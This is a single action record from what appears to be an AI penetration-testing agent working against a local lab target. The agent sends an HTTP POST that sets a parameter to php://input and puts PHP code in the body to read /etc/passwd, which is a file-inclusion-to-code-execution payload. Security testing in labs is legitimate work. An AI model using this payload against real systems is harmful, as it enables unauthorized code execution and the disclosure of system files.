# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试php://input伪协议配合POST body执行代码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或/etc/passwd内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"\u003c?php echo file_get_contents('/etc/passwd'); ?\u003e","content-type":"application/x-www-form-urlencoded","keyword":"root:","method":"POST","query-params":"id=php://input","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"human_readable_thought":"测试php://input伪协议配合POST body执行代码","identifier":"post_php_input_wrapper_test","next_movements":[{"id":"post_php_wrapper_test","op":"doing"}]}
```

